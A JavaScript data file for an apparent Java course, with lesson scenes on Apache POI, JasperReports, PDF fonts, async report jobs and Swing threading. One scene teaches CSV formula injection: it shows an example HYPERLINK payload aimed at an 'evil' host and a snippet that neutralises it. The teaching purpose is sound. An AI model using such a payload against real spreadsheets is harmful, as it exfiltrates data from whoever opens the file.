    ['Invoices as PDF.', '+p, u>p'],
    ['And in the warehouse something from 2009 is running.', '+s'],
    ['Nobody loves it. Everybody needs it.', '^e,p,s'],
  ]),
  sc(`w Workbook /g || s Sheet “Orders” /v
      h0 Product|Quantity
      r1 ·|·
      l Workbook → Sheet → Row → Cell /d`, [
    ['The file.', '-h0,r1, ^w'],
    ['A sheet.', 'w>s, L0'],
    ['A row, the first with the names.', '+h0, L1'],
    ['Another row.', '+r1, r10=Pen:g, L2'],
    ['A number as a NUMBER, not as text. Otherwise Excel does not add it up.', 'r11=3:g, L3'],
  ], 'Sheet s = wb.createSheet("Orders");\nRow head = s.createRow(0);\nrow.createCell(0).setCellValue("Pen");\nrow.createCell(1).setCellValue(3);'),
  sc(`a style: 0.00 /g || c0 c1|c2|c3|c4|…
      n $styles=1 || x per cell a new one: 64 000 is the end /b || f =SUM(B2:B9): shows 0 /b || e evaluateAll() /g`, [
    ['How a cell looks.', '-x,f,e, a>c0'],
    ['For every cell a new one?', '+x, n=64 000:b'],
    ['Exception. The file allows no more.', 'x:b'],
    ['Make ONE. Use it everywhere.', '-x, n=3:g, a>c0, c00:g, c01:g, c02:g, c03:g'],
    ['A formula. POI only writes it down.', '+f'],
    ['Have it calculated.', '+e, e>f, f==SUM(B2:B9): 417:g, L0'],
  ], 'sheet.createFreezePane(0, 1); evaluator.evaluateAll();'),
  sc(`d <db> 500 000 rows /v || x OutOfMemoryError /b || w window: 100 rows /g || f <file> file /v || s fetchSize /h
      m memory: XSSF~30 /g`, [
    ['Each cell an object.', '-x,w,f,s, d>m, m*120'],
    ['It grows.', 'd>m, m*320, m:h'],
    ['Down.', 'm*420, m:b, +x'],
    ['Only keep the last hundred.', '-x,m, +w, d>w, L0'],
    ['The older ones go to the disk.', '+f, w>f'],
    ['And do not fetch everything from the database at once either.', '+s, s>d'],
  ], 'try (var wb = new SXSSFWorkbook(100)) { … }'),
  sc(`h0 row|quantity
      a0 1|3
      b0 2|"3"
      c0 3|3 pieces
      d0 4|·
      r good: 1; 2 /g || e row 3: “3 pieces” is no number; row 4: empty /b`, [
    ['People have filled this in.', '-r,e, ^a0'],
    ['A number. A text that looks like one.', 'a01:g, b01:h'],
    ['And this.', 'c01:b'],
    ['Empty: the cell does not even exist. null!', 'd01:b'],
    ['Read everything as text first, then check.', '+r, L0'],
    ['Do not stop at the first mistake: say ALL, with the row.', '+e'],
  ], 'new DataFormatter().formatCellValue(cell)'),
  sc(`n customer name: =HYPERLINK("http://evil…"&A2) /b || c CSV /h || e Excel in accounting /v || x click: data go to a stranger /b || g '=HYPERLINK… only text /g`, [
    ['A strange name.', '-x,g, ^n'],
    ['Exported as it is.', 'n>c'],
    ['Begins with “=”? For Excel that is a formula.', 'c>e!, e:b'],
    ['One click.', 'e>>x!'],
    ['In CSV: put a sign in front.', '-x, +g, n>g, g>c, e:g, L0'],
    ['In .xlsx the cell has a type. There a text stays a text.', '^e'],
  ], 'if ("=+-@\\t\\r".indexOf(text.charAt(0)) >= 0) text = "\'" + text;'),
  sc(`j .jrxml: drawn /v || c compile: .jasper /h || d rows; parameters /v || f fill: JasperPrint /h || p PDF /g || x Excel /g
      b title · head · detail × n · sum /d`, [
    ['A template with bands.', '-p,x, ^j,b'],
    ['Once: compile. Not on every request!', 'j>c, L0'],
    ['Data into it.', 'c>f, d>f, L1'],
    ['The detail band repeats for each row.', '^b'],
    ['Finished pages.', 'f>>p, L2'],
    ['Or something else from the same.', 'f>>x'],
  ], 'JasperCompileManager.compileReport(in)\nJasperFillManager.fillReport(report, params, dataSource)\nJasperExportManager.exportReportToPdf(print)'),
  sc(`a laptop: “Łódź 49 €” ✓ /g || b container: “ ód 49 ” ✗ /b || f no fonts in there /h || g font in the JAR; embedded /g || t test in the SAME container /g`, [
    ['With me it works.', '-b,f,g,t, ^a'],
    ['Out there letters are missing.', '+b, a>b!'],
    ['A small image has no fonts.', '+f, f>b'],
    ['Take them along.', '+g, g>b, b=container: “Łódź 49 €” ✓:g, L0'],
    ['And look where it will really run.', '+t'],
  ], 'apt-get install -y fontconfig  +  font extension in the JAR'),
  sc(`a invoice; letter /v || b report with groups; sums /v || c merge; stamp; sign /v || d go on calculating /v
      a1 HTML → PDF /g || b1 JasperReports /g || c1 PDFBox /g || d1 Excel: POI /g || l iText: look at the licence! /b`, [
    ['What for what?', '-a1,b1,c1,d1,l, ^a,b,c,d'],
    ['HTML everybody can write.', 'a>>a1'],
    ['This is what it was made for.', 'b>>b1'],
    ['Finished PDFs.', 'c>>c1'],
    ['Not a PDF, please.', 'd>>d1'],
    ['Free is not always free.', '+l, L0'],
  ], 'iText ≥ 7: AGPL or commercial'),
  sc(`u user /v || r request: 40 s /b || x timeout; again; again /b || p POST /reports → 202 /g || j job /h || l link; 15 min /g`, [
    ['A large report.', '-x,p,j,l, u>r'],
    ['40 seconds. The browser gives up.', 'r>u!'],
    ['So once more. And once more. Now three are running.', '+x, u>r, u>r'],
    ['Better: “accepted, look here”.', '-r,x, +p, u>p, L0'],
    ['Somebody works in the background.', '+j, p>j'],
    ['Finished: a link that expires.', 'j>>l, l>u'],
  ], '202 Accepted, Location: /reports/42'),
  sc(`e EDT: draws; hears clicks /g || b button: load /v || d load: 5 s /b || w SwingWorker: another thread /h || t table /v || x window frozen /b`, [
    ['ONE thread does everything one sees.', '-w,x, ^e'],
    ['Click. It loads itself.', 'b>e, e>d'],
    ['For five seconds nobody draws. White.', '+x, e:b'],
    ['Give it to another one.', '-x, +w, e:g, b>w, w>d, L0'],
    ['Finished. But only the EDT may touch the table!', 'w>e'],
    ['Then it writes.', 'e>t, L1'],
  ], 'protected List<Row> doInBackground() { return repo.load(); }   // worker\nprotected void done() { table.setRows(get()); }              // EDT'),
  sc(`s Swing: since 1998; in the JDK /h || f JavaFX: separate; FXML; CSS /v || w web /g
      s1 existing ones; IntelliJ /h || f1 new; with devices or graphics /v || w1 everything else: nothing to install /g`, [
    ['What for a window?', '-s1,f1,w1, ^s,f,w'],
    ['Old, but well looked after.', 's>>s1'],
    ['More beautiful. Must be brought along.', 'f>>f1'],
    ['For most: this one.', 'w>>w1'],
    ['So ask first WHY it has to be a desktop.', '^w1'],
  ]),
  sc(`m MainFrame: 6 000 lines /b || a SQL in the button /b || b Thread.sleep /b || c table from any thread /b
      r rewrite everything /d || t test on what it does today /g || s1 SQL out → repository /g || s2 worker /g || s3 next window /g`, [
    ['You get it. 80,000 lines.', '-r,t,s1,s2,s3, ^m'],
    ['Open it.', 'm>a, m>b, m>c'],
    ['All new? The users need it on Monday.', '+r'],
    ['First hold on to what it does.', 'r:d, +t, t>m'],
    ['Then out, piece by piece.', '+s1, s1>a, a:g, +s2, b,c:g'],
    ['And the next window. It keeps running all the time.', '+s3, m:h, L0'],
  ], 'assert SwingUtilities.isEventDispatchThread();'),
  qa('What to remember.', [['large Excel', 'SXSSF', 'A window of 100.'], ['import', 'all mistakes', 'With the row.'], ['name with =', 'only text', 'Otherwise it runs.'], ['PDF', 'take fonts along', 'Test in the container.'], ['window', 'EDT only draws', 'Worker loads.']], 'The recipient opens it in Excel, not in your test.'),
];

export default {
  'quarkus-micronaut-helidon': lesson(['The question', 'Classic start', 'Micronaut', 'Quarkus', 'Dev mode', 'Helidon', 'MicroProfile', 'Native image', 'The JVM catches up', 'Hidden costs', 'Comparison', 'The rest', 'When to change', 'In the interview'], fw),
  'lombok-mapstruct': lesson(['Boilerplate', 'How Lombok works', 'The harmless ones', '@Data', '@Data on entities', '@Builder', 'Records', 'Rules', 'MapStruct', '@Mapping', 'The forgotten field', 'Updating', 'Both together', 'Summary'], lombok),
  'kotlin-interop': lesson(['Why Kotlin?', 'Reading', 'Null safety', 'Platform types', 'data class', 'Extension functions', 'object, companion', 'Exceptions', 'Kotlin and Spring', 'Coroutines', 'Mixing', 'Java or Kotlin', 'Migration', 'Summary'], kotlin),
  'netty-vertx': lesson(['Under the surface', 'Event loop', 'Netty parts', 'No messages in TCP', 'ByteBuf', 'Server', 'A blocked loop', 'Back pressure', 'Vert.x', 'Futures', 'Virtual threads', 'Testing', 'Protections', 'Summary'], netty),
  'reports-desktop': lesson(['Unloved, but asked for', 'POI basics', 'Styles, formulas', 'Large files', 'Import', 'Formula injection', 'JasperReports', 'Fonts and pages', 'Other ways', 'As a job', 'UI thread', 'Swing or JavaFX', 'Legacy Swing', 'Summary'], reports),
};
